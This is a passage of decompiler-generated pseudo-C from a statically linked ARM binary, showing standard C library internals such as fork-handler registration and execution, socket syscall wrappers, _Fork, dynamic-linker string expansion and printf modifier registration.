  *piVar15 = iVar16;
  piVar13[1] = (int)piVar13;
  *piVar13 = (int)piVar13;
  piVar14[1] = (int)piVar14;
  *piVar14 = (int)piVar14;
  if (cVar1 == '\0') {
    *(int **)(iVar4 + -0x480) = piVar13;
    *(int **)(iVar4 + -0x47c) = piVar13;
    piVar13[1] = iVar4 + -0x480;
    (*(code *)&SUB_ffff0fa0)();
    *extraout_r3 = iVar4 + -0x480;
  }
  else {
    *(int **)(iVar4 + -0x480) = piVar14;
    *(int **)(iVar4 + -0x47c) = piVar14;
    piVar14[1] = iVar4 + -0x480;
    (*(code *)&SUB_ffff0fa0)();
    *piVar14 = iVar4 + -0x480;
  }
  __run_postfork_handlers(1,bVar2,puVar3,uVar7);
  iVar4 = 0;
LAB_000236ac:
  if (local_2c != **(int **)(DAT_00023908 + 0x236bc + DAT_000238a4)) {
    __stack_chk_fail();
  }
  return iVar4;
}

// ---- __register_atfork @ 00023964 ----

undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 extraout_r1;
  uint uVar2;
  int *extraout_r2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  int *piVar6;
  void *pvVar7;
  undefined4 *puVar8;
  void *__ptr;
  int iVar9;
  bool bVar10;
  
  piVar6 = (int *)(DAT_00023ba8 + 0x23978);
  uVar1 = 1;
  piVar5 = piVar6;
  do {
    iVar3 = *piVar5;
    bVar10 = true;
    if (iVar3 != 0) goto LAB_000239b0;
    (*(code *)&SUB_ffff0fc0)(0,uVar1);
    uVar1 = extraout_r1;
    piVar5 = extraout_r2;
  } while (!bVar10);
  iVar3 = 0;
LAB_000239b0:
  if (iVar3 != 0) {
    __lll_lock_wait_private(piVar6);
  }
  iVar3 = DAT_00023bac;
  piVar5 = (int *)(DAT_00023bac + 0x239c4);
  if (*(int *)(DAT_00023bac + 0x239cc) == 0 && *(int *)(DAT_00023bac + 0x239d0) == 0) {
    *(undefined4 *)(DAT_00023bac + 0x239d4) = 0;
    *(undefined4 *)(iVar3 + 0x239d8) = 0x30;
    iVar9 = 0;
    *(int *)(iVar3 + 0x239dc) = iVar3 + 0x239e4;
LAB_000239ec:
    puVar8 = (undefined4 *)(*(int *)(DAT_00023bb0 + 0x23a10) + iVar9 * 0x18);
LAB_00023a04:
    iVar3 = DAT_00023bb4;
    *(int *)(DAT_00023bb4 + 0x23a24) = iVar9 + 1;
    if (puVar8 != (undefined4 *)0x0) {
      uVar2 = *(uint *)(iVar3 + 0x23a1c);
      uVar4 = *(uint *)(iVar3 + 0x23a20);
      *puVar8 = param_1;
      puVar8[1] = param_2;
      puVar8[2] = param_3;
      puVar8[3] = param_4;
      iVar3 = DAT_00023bb8;
      if (CARRY4(uVar4,(uint)(0xfffffffe < uVar2))) {
        __libc_fatal((int)&DAT_00023ba8 + DAT_00023bcc);
      }
      piVar5 = (int *)(DAT_00023bb8 + 0x23a58);
      iVar9 = uVar4 + (0xfffffffe < uVar2);
      *(uint *)(DAT_00023bb8 + 0x23a60) = uVar2 + 1;
      *(int *)(iVar3 + 0x23a64) = iVar9;
      puVar8[4] = uVar2 + 1;
      puVar8[5] = iVar9;
      iVar3 = *piVar5;
      do {
        iVar9 = iVar3;
        iVar3 = __sync_val_compare_and_swap_4(piVar5,iVar9,0);
      } while (iVar3 != iVar9);
      if (1 < iVar9) {
        __lll_lock_wake_private(DAT_00023bbc + 0x23b2c);
      }
      return 0;
    }
  }
  else {
    if (*(int *)(DAT_00023bac + 0x239d8) == -1) {
      iVar3 = *piVar5;
      do {
        iVar9 = iVar3;
        iVar3 = __sync_val_compare_and_swap_4(piVar5,iVar9,0);
      } while (iVar3 != iVar9);
      goto joined_r0x00023b08;
    }
    iVar9 = *(int *)(DAT_00023bac + 0x239d4);
    if (iVar9 != *(int *)(DAT_00023bac + 0x239d8)) goto LAB_000239ec;
    pvVar7 = (void *)(DAT_00023bac + 0x239e4);
    iVar9 = __libc_dynarray_emplace_enlarge(DAT_00023bac + 0x239d4,pvVar7,0x18);
    __ptr = *(void **)(iVar3 + 0x239dc);
    if (iVar9 != 0) {
      iVar9 = *(int *)(iVar3 + 0x239d4);
      puVar8 = (undefined4 *)((int)__ptr + iVar9 * 0x18);
      goto LAB_00023a04;
    }
    if (__ptr != pvVar7) {
      free(__ptr);
    }
    iVar3 = DAT_00023bc0;
    *(int *)(DAT_00023bc0 + 0x23b68) = DAT_00023bc0 + 0x23b70;
    *(undefined4 *)(iVar3 + 0x23b60) = 0;
    *(undefined4 *)(iVar3 + 0x23b64) = 0xffffffff;
  }
  piVar5 = (int *)(DAT_00023bc4 + 0x23b68);
  iVar3 = *piVar5;
  do {
    iVar9 = iVar3;
    iVar3 = __sync_val_compare_and_swap_4(piVar5,iVar9,0);
  } while (iVar3 != iVar9);
joined_r0x00023b08:
  if (1 < iVar9) {
    __lll_lock_wake_private(DAT_00023bc8 + 0x23b98);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 00023bd0 ----

void __unregister_atfork(int param_1)

{
  undefined4 uVar1;
  int *piVar2;
  int *extraout_r2;
  uint uVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  uint uVar8;
  undefined8 *puVar9;
  undefined8 *puVar10;
  undefined8 *puVar11;
  undefined8 *puVar12;
  bool bVar13;
  undefined8 *puVar14;
  undefined8 uVar15;
  
  piVar2 = (int *)(DAT_00023d78 + 0x23be0);
  uVar1 = 1;
  iVar5 = param_1;
  do {
    uVar15 = CONCAT44(uVar1,iVar5);
    iVar5 = *piVar2;
    bVar13 = true;
    if (iVar5 != 0) goto LAB_00023c0c;
    uVar15 = (*(code *)&SUB_ffff0fc0)(0);
    uVar1 = (undefined4)((ulonglong)uVar15 >> 0x20);
    iVar5 = (int)uVar15;
    piVar2 = extraout_r2;
  } while (!bVar13);
  iVar5 = 0;
LAB_00023c0c:
  if (iVar5 != 0) {
    uVar15 = __lll_lock_wait_private(piVar2);
  }
  iVar5 = *(int *)(DAT_00023d7c + 0x23c30);
  if (iVar5 != 0) {
    iVar6 = 0;
    puVar9 = *(undefined8 **)(DAT_00023d7c + 0x23c38);
    do {
      iVar6 = iVar6 + 1;
      if (param_1 == *(int *)((int)puVar9 + 0xc)) {
        puVar11 = *(undefined8 **)(DAT_00023d7c + 0x23c38) + iVar5 * 3;
        puVar12 = puVar9 + 3;
        puVar10 = puVar9;
        if (puVar11 == puVar12) {
          uVar3 = 1;
        }
        else {
          do {
            bVar13 = *(int *)((int)puVar12 + 0xc) != param_1;
            puVar14 = puVar10;
            if (bVar13) {
              uVar1 = *(undefined4 *)((int)puVar12 + 4);
              uVar4 = *(undefined4 *)(puVar12 + 1);
              uVar7 = *(undefined4 *)((int)puVar12 + 0xc);
              *(undefined4 *)puVar10 = *(undefined4 *)puVar12;
              *(undefined4 *)((int)puVar10 + 4) = uVar1;
              *(undefined4 *)(puVar10 + 1) = uVar4;
              *(undefined4 *)((int)puVar10 + 0xc) = uVar7;
              puVar14 = puVar10 + 2;
              uVar15 = puVar12[2];
            }
            puVar12 = puVar12 + 3;
            if (bVar13) {
              puVar10 = puVar10 + 3;
              *puVar14 = uVar15;
            }
          } while (puVar11 != puVar12);
          puVar12 = (undefined8 *)
                    ((int)puVar9 + ((int)puVar11 + (-0x30 - (int)puVar9) & 0xfffffff8U) + 0x30);
          uVar3 = ((int)puVar12 - (int)puVar10 >> 3) * -0x55555555;
        }
        if (puVar12 != puVar10) {
          bVar13 = false;
          uVar8 = 0;
          do {
            uVar8 = uVar8 + 1;
            if (iVar5 != 0) {
              iVar5 = iVar5 + -1;
              bVar13 = true;
            }
          } while (uVar8 < uVar3);
          if (bVar13) {
            *(int *)(DAT_00023d80 + 0x23d3c) = iVar5;
          }
        }
        break;
      }
      puVar9 = puVar9 + 3;
    } while (iVar5 != iVar6);
  }
  piVar2 = (int *)(DAT_00023d84 + 0x23d38);
  iVar5 = *piVar2;
  do {
    iVar6 = iVar5;
    iVar5 = __sync_val_compare_and_swap_4(piVar2,iVar6,0);
  } while (iVar5 != iVar6);
  if (iVar6 < 2) {
    return;
  }
  __lll_lock_wake_private(DAT_00023d88 + 0x23d6c);
  return;
}

// ---- __run_prefork_handlers @ 00023d8c ----

undefined8 __run_prefork_handlers(int param_1)

{
  uint *puVar1;
  uint *puVar2;
  undefined8 uVar3;
  uint uVar4;
  undefined4 uVar5;
  undefined4 extraout_r1;
  int iVar6;
  undefined4 extraout_r1_00;
  int *piVar7;
  int *extraout_r2;
  code *pcVar8;
  int *piVar9;
  int *extraout_r2_00;
  int iVar10;
  int iVar11;
  undefined4 *unaff_r4;
  uint uVar12;
  uint uVar13;
  uint unaff_r7;
  uint unaff_r8;
  bool bVar14;
  
  if (param_1 != 0) {
    uVar5 = 1;
    piVar7 = (int *)(DAT_00023f50 + 0x23dac);
    unaff_r4 = (undefined4 *)0x0;
    do {
      iVar10 = *piVar7;
      bVar14 = true;
      if (iVar10 != 0) goto LAB_00023dd0;
      (*(code *)&SUB_ffff0fc0)(0,uVar5);
      uVar5 = extraout_r1;
      piVar7 = extraout_r2;
    } while (!bVar14);
    iVar10 = 0;
LAB_00023dd0:
    if (iVar10 != 0) {
      __lll_lock_wait_private(piVar7);
    }
  }
  iVar10 = DAT_00023f58;
  uVar4 = *(uint *)(DAT_00023f54 + 0x23df4);
  uVar3 = *(undefined8 *)(DAT_00023f54 + 0x23dec);
  if (uVar4 == 0) {
    return uVar3;
  }
  uVar12 = uVar4 - 1;
  piVar7 = (int *)(DAT_00023f58 + 0x23e0c);
  uVar13 = uVar4;
  if (uVar4 <= uVar12) goto LAB_00023e8c;
LAB_00023e0c:
  iVar11 = *(int *)(iVar10 + 0x23e24);
  pcVar8 = *(code **)(iVar11 + uVar12 * 0x18);
  unaff_r4 = (undefined4 *)(iVar11 + uVar12 * 0x18);
  unaff_r7 = unaff_r4[4];
  unaff_r8 = unaff_r4[5];
  if (pcVar8 != (code *)0x0) {
    if (param_1 != 0) goto LAB_00023e94;
    (*pcVar8)();
    uVar4 = *(uint *)(iVar10 + 0x23e1c);
    iVar11 = *(int *)(iVar10 + 0x23e24);
  }
  do {
    iVar11 = iVar11 + uVar13 * 0x18;
    do {
      uVar13 = uVar12;
      if (uVar13 == 0) {
        return uVar3;
      }
      if (uVar4 <= uVar13 - 1) {
        uVar4 = __libc_dynarray_at_failure();
        break;
      }
      puVar1 = (uint *)(iVar11 + -0x20);
      puVar2 = (uint *)(iVar11 + -0x1c);
      iVar11 = iVar11 + -0x18;
      uVar12 = uVar13 - 1;
    } while (unaff_r8 < *puVar2 || *puVar2 - unaff_r8 < (uint)(unaff_r7 <= *puVar1));
    uVar12 = uVar13 - 1;
    if (uVar12 < uVar4) goto LAB_00023e0c;
LAB_00023e8c:
    __libc_dynarray_at_failure(uVar4,uVar12);
LAB_00023e94:
    iVar11 = *piVar7;
    do {
      iVar6 = iVar11;
      iVar11 = __sync_val_compare_and_swap_4(piVar7,iVar6,0);
    } while (iVar11 != iVar6);
    if (iVar6 < 2) {
      (*(code *)*unaff_r4)();
    }
    else {
      __lll_lock_wake_private(DAT_00023f60 + 0x23f44);
      (*(code *)*unaff_r4)();
    }
    uVar5 = 1;
    piVar9 = (int *)(DAT_00023f5c + 0x23ed4);
    unaff_r4 = (undefined4 *)0x0;
    do {
      iVar11 = *piVar9;
      bVar14 = true;
      if (iVar11 != 0) goto LAB_00023ef8;
      (*(code *)&SUB_ffff0fc0)(0,uVar5);
      uVar5 = extraout_r1_00;
      piVar9 = extraout_r2_00;
    } while (!bVar14);
    iVar11 = 0;
LAB_00023ef8:
    if (iVar11 != 0) {
      __lll_lock_wait_private(piVar9);
    }
    uVar4 = piVar9[4];
    iVar11 = piVar9[6];
  } while( true );
}

// ---- __run_postfork_handlers @ 00023f64 ----

void __run_postfork_handlers(int param_1,uint param_2,uint param_3,uint param_4)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint extraout_r1;
  uint extraout_r1_00;
  uint extraout_r1_01;
  uint extraout_r1_02;
  int iVar7;
  int *piVar8;
  int *extraout_r2;
  uint uVar9;
  uint uVar10;
  code *pcVar11;
  int iVar12;
  uint uVar13;
  int iVar14;
  uint uVar15;
  uint uVar16;
  int *piVar17;
  bool bVar18;
  
  iVar1 = DAT_000241dc;
  iVar7 = DAT_000241d8;
  iVar4 = DAT_000241d4;
  piVar17 = (int *)(DAT_000241d4 + 0x23f78);
  uVar2 = *(uint *)(DAT_000241d4 + 0x23f88);
  if (uVar2 != 0) {
    uVar13 = 0;
    uVar6 = param_2;
    uVar10 = param_3;
LAB_00023fa0:
    iVar12 = *(int *)(iVar4 + 0x23f90) + uVar13 * 0x18;
    uVar15 = *(uint *)(iVar12 + 0x10);
    uVar16 = *(uint *)(iVar12 + 0x14);
    iVar14 = uVar13 * 0x18;
    if (uVar16 < param_4 || param_4 - uVar16 < (uint)(uVar15 <= param_3)) {
      if (param_2 != 0) goto LAB_0002400c;
      if (param_1 == 1) {
        if (*(code **)(iVar12 + 8) != (code *)0x0) {
          (**(code **)(iVar12 + 8))(uVar2,uVar6,uVar10);
          uVar6 = extraout_r1_01;
          goto LAB_00024110;
        }
      }
      else if ((param_1 == 2) && (*(code **)(iVar12 + 4) != (code *)0x0)) {
        (**(code **)(iVar12 + 4))();
        uVar6 = extraout_r1_00;
LAB_00024110:
        uVar2 = *(uint *)(iVar7 + 0x23fa8);
        if (uVar2 <= uVar13) goto LAB_000240b8;
        goto LAB_0002411c;
      }
LAB_00023fe8:
      uVar13 = uVar13 + 1;
      do {
        if (uVar2 <= uVar13) break;
        uVar2 = *(uint *)(iVar1 + 0x23fac);
        if (uVar13 < uVar2) goto LAB_00023fa0;
        __libc_dynarray_at_failure(uVar2,uVar13);
LAB_0002400c:
        iVar3 = *piVar17;
        do {
          iVar5 = iVar3;
          iVar3 = __sync_val_compare_and_swap_4(piVar17,iVar5,0);
        } while (iVar3 != iVar5);
        if (1 < iVar5) {
          __lll_lock_wake_private(DAT_000241e4 + 0x24170);
        }
        if (param_1 == 1) {
          pcVar11 = *(code **)(iVar12 + 8);
joined_r0x00024158:
          if (pcVar11 != (code *)0x0) {
            (*pcVar11)();
          }
        }
        else if (param_1 == 2) {
          pcVar11 = *(code **)(iVar12 + 4);
          goto joined_r0x00024158;
        }
        uVar6 = 1;
        piVar8 = (int *)(DAT_000241e0 + 0x24080);
        iVar12 = 0;
        do {
          iVar3 = *piVar8;
          bVar18 = true;
          if (iVar3 != 0) goto LAB_000240a4;
          (*(code *)&SUB_ffff0fc0)(0,uVar6);
          uVar6 = extraout_r1;
          piVar8 = extraout_r2;
        } while (!bVar18);
        iVar3 = 0;
LAB_000240a4:
        if (iVar3 != 0) {
          __lll_lock_wait_private(piVar8);
          uVar6 = extraout_r1_02;
        }
        uVar2 = *(uint *)(iVar7 + 0x23fa8);
        if (uVar13 < uVar2) {
LAB_0002411c:
          iVar3 = *(int *)(iVar7 + 0x23fb0);
          iVar14 = iVar3 + iVar14;
          uVar6 = *(uint *)(iVar14 + 0x10);
          uVar10 = *(uint *)(iVar14 + 0x14);
          if (uVar16 == uVar10 && uVar15 == uVar6) goto LAB_00023fe8;
        }
        else {
LAB_000240b8:
          if (uVar2 == 0) break;
          iVar3 = *(int *)(iVar7 + 0x23fb0);
        }
        uVar13 = 0;
        while( true ) {
          bVar18 = *(uint *)(iVar3 + 0x10) <= uVar15;
          uVar9 = *(uint *)(iVar3 + 0x14);
          uVar10 = uVar16 - (uVar9 + !bVar18);
          if (uVar16 <= uVar9 && (uint)bVar18 <= uVar16 - uVar9) break;
          uVar13 = uVar13 + 1;
          iVar3 = iVar3 + 0x18;
          if (uVar2 <= uVar13) goto LAB_000240ec;
        }
      } while( true );
    }
  }
LAB_000240ec:
  if (param_2 != 0) {
    piVar17 = (int *)(DAT_000241e8 + 0x2419c);
    iVar4 = *piVar17;
    do {
      iVar7 = iVar4;
      iVar4 = __sync_val_compare_and_swap_4(piVar17,iVar7,0);
    } while (iVar4 != iVar7);
    if (1 < iVar7) {
      __lll_lock_wake_private(DAT_000241ec + 0x241cc);
      return;
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 000241f0 ----

void __libc_atfork_freemem(void)

{
  undefined4 uVar1;
  undefined4 extraout_r1;
  int iVar2;
  int *piVar3;
  int *extraout_r2;
  int iVar4;
  bool bVar5;
  
  piVar3 = (int *)(DAT_000242b0 + 0x24200);
  uVar1 = 1;
  do {
    iVar4 = *piVar3;
    bVar5 = true;
    if (iVar4 != 0) goto LAB_00024228;
    (*(code *)&SUB_ffff0fc0)(0,uVar1);
    uVar1 = extraout_r1;
    piVar3 = extraout_r2;
  } while (!bVar5);
  iVar4 = 0;
LAB_00024228:
  if (iVar4 != 0) {
    __lll_lock_wait_private(piVar3);
  }
  if (*(void **)(DAT_000242b4 + 0x24254) != (void *)(DAT_000242b4 + 0x2425c)) {
    free(*(void **)(DAT_000242b4 + 0x24254));
  }
  iVar4 = DAT_000242b8;
  piVar3 = (int *)(DAT_000242b8 + 0x2425c);
  *(undefined4 *)(DAT_000242b8 + 0x2426c) = 0;
  *(undefined4 *)(iVar4 + 0x24270) = 0x30;
  *(int *)(iVar4 + 0x24274) = iVar4 + 0x2427c;
  iVar4 = *piVar3;
  do {
    iVar2 = iVar4;
    iVar4 = __sync_val_compare_and_swap_4(piVar3,iVar2,0);
  } while (iVar4 != iVar2);
  if (iVar2 < 2) {
    return;
  }
  __lll_lock_wake_private(DAT_000242bc + 0x242a4);
  return;
}

// ---- connect @ 00026c60 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = __syscall_cancel();
  return iVar1;
}

// ---- recvfrom @ 00026eb8 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel();
  return sVar1;
}

// ---- sendto @ 00026f10 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel();
  return sVar1;
}

// ---- socket @ 000270f0 ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  software_interrupt(0);
  if ((uint)__domain < 0xfffff000) {
    return __domain;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __getrandom_fork_subprocess @ 0002a26c ----

void __getrandom_fork_subprocess(void)

{
  return;
}

// ---- __isoc23_strtoul @ 0002aad4 ----

void __isoc23_strtoul(undefined4 param_1)

{
  undefined4 extraout_r2;
  int extraout_r3;
  undefined8 uVar1;
  
  uVar1 = __aeabi_read_tp();
  ____strtoul_l_internal
            (param_1,(int)((ulonglong)uVar1 >> 0x20),extraout_r2,0,1,
             *(undefined4 *)((int)uVar1 + extraout_r3));
  return;
}

// ---- __isoc23_strtoul_l @ 0002b0ac ----

void __isoc23_strtoul_l(void)

{
  ____strtoul_l_internal();
  return;
}

// ---- _Fork @ 0003a998 ----

uint _Fork(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined1 auStack_24 [8];
  int local_1c;
  
  iVar1 = DAT_0003aa90;
  local_1c = **(int **)(DAT_0003aa88 + 0x3a9ac + DAT_0003aa8c);
  __abort_lock_rdlock(auStack_24,param_2,DAT_0003aa88 + 0x3a9ac,0);
  iVar2 = __aeabi_read_tp();
  uVar3 = DAT_0003aa94;
  software_interrupt(0);
  if (DAT_0003aa94 < 0xfffff001) {
    if (DAT_0003aa94 == 0) {
      *(int *)(iVar2 + -0x474) = iVar2 + -0x474;
      software_interrupt(0);
      if (*(int *)(iVar1 + 0x3a9e0 + DAT_0003aa9c) != 0) {
        __getrandom_fork_subprocess(iVar2 + -0x474,0xc,0);
      }
    }
  }
  else {
    uVar3 = 0xffffffff;
    *(uint *)(iVar2 + *(int *)(DAT_0003aaa4 + 0x3aa7c)) = -DAT_0003aa94;
  }
  __abort_lock_unlock(auStack_24);
  if (local_1c == **(int **)(DAT_0003aaa0 + 0x3aa4c + DAT_0003aa8c)) {
    return uVar3;
  }
  __stack_chk_fail();
}

// ---- expand_dynamic_string_token @ 0003e87c ----

void expand_dynamic_string_token(int param_1,char *param_2)

{
  int iVar1;
  size_t sVar2;
  char *__s;
  uint uVar3;
  void *pvVar4;
  uint uVar5;
  int iVar6;
  
  iVar1 = _dl_dst_count(param_2);
  iVar6 = DAT_0003e95c + 0x3e89c;
  if (iVar1 == 0) {
    strdup(param_2);
    return;
  }
  sVar2 = strlen(param_2);
  __s = *(char **)(param_1 + 0x1c0);
  if (__s == (char *)0x0) {
    if (**(char **)(param_1 + 4) != '\0') {
      __libc_assert_fail(DAT_0003e96c + 0x3e958,DAT_0003e968 + 0x3e954,0x188,DAT_0003e964 + 0x3e950)
      ;
    }
    __s = (char *)_dl_get_origin();
    *(char **)(param_1 + 0x1c0) = __s;
    if ((char *)0xfffffffd < __s + -1) goto LAB_0003e934;
  }
  else if (__s == (char *)0xffffffff) {
LAB_0003e934:
    uVar3 = 0;
    goto LAB_0003e8cc;
  }
  uVar3 = strlen(__s);
LAB_0003e8cc:
  uVar5 = **(uint **)(iVar6 + DAT_0003e960);
  if (uVar5 < 0x15) {
    uVar5 = 0x15;
  }
  if (uVar5 < uVar3) {
    uVar5 = uVar3;
  }
  pvVar4 = malloc(iVar1 * (uVar5 - 4) + sVar2 + 1);
  if (pvVar4 == (void *)0x0) {
    return;
  }
  _dl_dst_substitute(param_1,param_2);
  return;
}

// ---- relocate_pc24 @ 000439dc ----

void relocate_pc24(int param_1,int param_2,uint *param_3,int param_4)

{
  int iVar1;
  void *pvVar2;
  uint *puVar3;
  int iVar4;
  uint uVar5;
  int *piVar6;
  size_t *psVar7;
  uint uVar8;
  bool bVar9;
  
  iVar4 = DAT_00043b30;
  uVar8 = (param_2 + param_4) - (int)param_3;
  if ((uVar8 & 0xfe000000) != 0xfe000000 && (uVar8 & 0xfe000000) != 0) {
    piVar6 = (int *)(DAT_00043b30 + 0x43a1c);
    pvVar2 = (void *)*piVar6;
    if (pvVar2 == (void *)0x0) {
      psVar7 = *(size_t **)(DAT_00043b2c + 0x43a08 + DAT_00043b34);
      pvVar2 = mmap((void *)0x0,*psVar7,7,0x22,-1,0);
      if (pvVar2 == (void *)0xffffffff) {
        _dl_signal_error(0,*(undefined4 *)(param_1 + 4),0,DAT_00043b54 + 0x43b28);
      }
      iVar4 = *(int *)(iVar4 + 0x43a20);
      *piVar6 = (int)pvVar2;
      if (iVar4 != 0) {
        __libc_assert_fail(DAT_00043b48 + 0x43afc,DAT_00043b44 + 0x43af8,DAT_00043b4c,
                           DAT_00043b40 + 0x43af4);
      }
    }
    else {
      iVar4 = *(int *)(DAT_00043b30 + 0x43a20);
      psVar7 = *(size_t **)(DAT_00043b2c + 0x43a08 + DAT_00043b34);
    }
    *(undefined4 *)((int)pvVar2 + iVar4) = DAT_00043b38;
    iVar1 = DAT_00043b3c;
    uVar5 = iVar4 + 8;
    bVar9 = *psVar7 <= uVar5;
    puVar3 = (uint *)(DAT_00043b3c + 0x43a5c);
    *(uint *)(DAT_00043b3c + 0x43a60) = uVar5;
    *(int *)((int)pvVar2 + iVar4 + 4) = param_2;
    if (bVar9) {
      uVar5 = 0;
    }
    uVar8 = (int)pvVar2 + (param_4 - (int)param_3) + iVar4;
    if (bVar9) {
      *puVar3 = uVar5;
      *(uint *)(iVar1 + 0x43a60) = uVar5;
    }
    if ((uVar8 & 0xfe000000) != 0xfe000000 && (uVar8 & 0xfe000000) != 0) {
      _dl_signal_error(0,*(undefined4 *)(param_1 + 4),0,DAT_00043b50 + 0x43b10);
    }
  }
  *param_3 = *param_3 & 0xff000000 | (uVar8 << 6) >> 8;
  return;
}

// ---- register_printf_modifier @ 00059b68 ----

undefined4 register_printf_modifier(uint *param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 *puVar2;
  void *pvVar3;
  undefined4 extraout_r1;
  int iVar4;
  undefined4 uVar5;
  undefined4 extraout_r2;
  int *piVar6;
  int *extraout_r2_00;
  int extraout_r3;
  uint uVar7;
  uint *puVar8;
  uint *puVar9;
  bool bVar10;
  
  uVar7 = *param_1;
  puVar8 = param_1;
  if (uVar7 == 0) {
LAB_00059b98:
    uVar5 = 0x16;
LAB_00059b9c:
    iVar1 = __aeabi_read_tp(param_1,param_2,uVar5,*(undefined4 *)(DAT_00059cf4 + 0x59bac));
    *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
    return 0xffffffff;
  }
  do {
    if (0xff < uVar7) goto LAB_00059b98;
    puVar8 = puVar8 + 1;
    uVar7 = *puVar8;
  } while (uVar7 != 0);
  if (*(int *)(DAT_00059cf8 + 0x59bc4) - 0x10U < 8) {
    uVar5 = 0x1c;
    goto LAB_00059b9c;
  }
  piVar6 = (int *)(DAT_00059cf8 + 0x59bc8);
  uVar5 = 1;
  do {
    iVar1 = *piVar6;
    bVar10 = true;
    if (iVar1 != 0) goto LAB_00059c00;
    (*(code *)&SUB_ffff0fc0)(0,uVar5);
    uVar5 = extraout_r1;
    piVar6 = extraout_r2_00;
  } while (!bVar10);
  iVar1 = 0;
LAB_00059c00:
  if (iVar1 != 0) {
    __lll_lock_wait_private(piVar6);
  }
  iVar1 = DAT_00059cfc;
  if (*(int *)(DAT_00059cfc + 0x59c1c) == 0) {
    pvVar3 = calloc(0xff,4);
    *(void **)(iVar1 + 0x59c1c) = pvVar3;
    if (pvVar3 != (void *)0x0) goto LAB_00059c1c;
  }
  else {
LAB_00059c1c:
    puVar2 = (undefined4 *)malloc(((int)puVar8 - (int)param_1) + 8);
    iVar1 = DAT_00059d00;
    if (puVar2 != (undefined4 *)0x0) {
      puVar9 = (uint *)(DAT_00059d00 + 0x59c40);
      uVar7 = *puVar9;
      *puVar2 = *(undefined4 *)(*(int *)(DAT_00059d00 + 0x59c48) + (*param_1 & 0xff) * 4);
      puVar2[1] = 1 << (uVar7 & 0xff);
      *puVar9 = uVar7 + 1;
      wmemcpy(puVar2 + 2,(wchar_t *)(param_1 + 1),(int)puVar8 - (int)param_1 >> 2);
      uVar5 = puVar2[1];
      *(undefined4 **)(*(int *)(iVar1 + 0x59c48) + (uint)(byte)*param_1 * 4) = puVar2;
      goto LAB_00059c84;
    }
  }
  uVar5 = 0xffffffff;
LAB_00059c84:
  piVar6 = (int *)(DAT_00059d04 + 0x59c94);
  iVar1 = *piVar6;
  do {
    iVar4 = iVar1;
    iVar1 = __sync_val_compare_and_swap_4(piVar6,iVar4,0);
  } while (iVar1 != iVar4);
  if (iVar4 < 2) {
    return uVar5;
  }
  __lll_lock_wake_private(DAT_00059d08 + 0x59cc4);
  return uVar5;
}

// ---- __handle_registered_modifier_mb @ 00059d0c ----

undefined4 __handle_registered_modifier_mb(undefined4 *param_1,int param_2)

{
  uint *puVar1;
  int *piVar2;
  uint *puVar3;
  int iVar4;
  uint uVar5;
  byte *pbVar6;
  byte *pbVar7;
  int iVar8;
  byte *pbVar9;
  int iVar10;
  uint uVar11;
  byte *pbVar12;
  
  pbVar7 = (byte *)*param_1;
  piVar2 = *(int **)(*(int *)(DAT_00059e44 + 0x59d28) + (uint)*pbVar7 * 4);
  if (piVar2 != (int *)0x0) {
    pbVar6 = pbVar7 + 1;
    uVar5 = (uint)*pbVar6;
    pbVar9 = (byte *)0x0;
    iVar8 = 0;
    iVar10 = 0;
    if (uVar5 == 0) goto LAB_00059dfc;
    do {
      while( true ) {
        puVar1 = (uint *)(piVar2 + 2);
        uVar11 = uVar5;
        pbVar12 = pbVar6;
        do {
          puVar3 = puVar1;
          if (*puVar3 == 0) {
            if ((int)pbVar12 - (int)pbVar7 <= iVar8) goto LAB_00059dac;
            iVar10 = piVar2[1];
            iVar8 = (int)pbVar12 - (int)pbVar7;
            piVar2 = (int *)*piVar2;
            pbVar9 = pbVar12;
            goto joined_r0x00059da0;
          }
          if (uVar11 != *puVar3) goto LAB_00059dac;
          pbVar12 = pbVar12 + 1;
          uVar11 = (uint)*pbVar12;
          puVar1 = puVar3 + 1;
        } while (uVar11 != 0);
        if (puVar3[1] != 0) break;
        while( true ) {
          iVar4 = (int)pbVar12 - (int)pbVar7;
          if (iVar8 < iVar4) {
            iVar10 = piVar2[1];
          }
          piVar2 = (int *)*piVar2;
          if (iVar8 < iVar4) {
            iVar8 = iVar4;
            pbVar9 = pbVar12;
          }
          if (piVar2 == (int *)0x0) goto LAB_00059db8;
          if (uVar5 != 0) break;
LAB_00059dfc:
          iVar4 = piVar2[2];
          while (pbVar12 = pbVar6, iVar4 != 0) {
            piVar2 = (int *)*piVar2;
            if (piVar2 == (int *)0x0) goto LAB_00059db8;
            iVar4 = piVar2[2];
          }
        }
      }
LAB_00059dac:
      piVar2 = (int *)*piVar2;
joined_r0x00059da0:
    } while (piVar2 != (int *)0x0);
LAB_00059db8:
    if (iVar10 != 0) {
      *(ushort *)(param_2 + 0xe) = *(ushort *)(param_2 + 0xe) | (ushort)iVar10;
      *param_1 = pbVar9;
      return 0;
    }
  }
  return 1;
}

// ---- __handle_registered_modifier_wc @ 00059e48 ----

undefined4 __handle_registered_modifier_wc(undefined4 *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  uint uVar5;
  int *piVar6;
  int iVar7;
  int *piVar8;
  int *piVar9;
  int iVar10;
  int iVar11;
  int *piVar12;
  
  piVar8 = (int *)*param_1;
  piVar2 = *(int **)(*(int *)(DAT_00059f60 + 0x59e64) + *piVar8 * 4);
  if (piVar2 != (int *)0x0) {
    piVar9 = (int *)0x0;
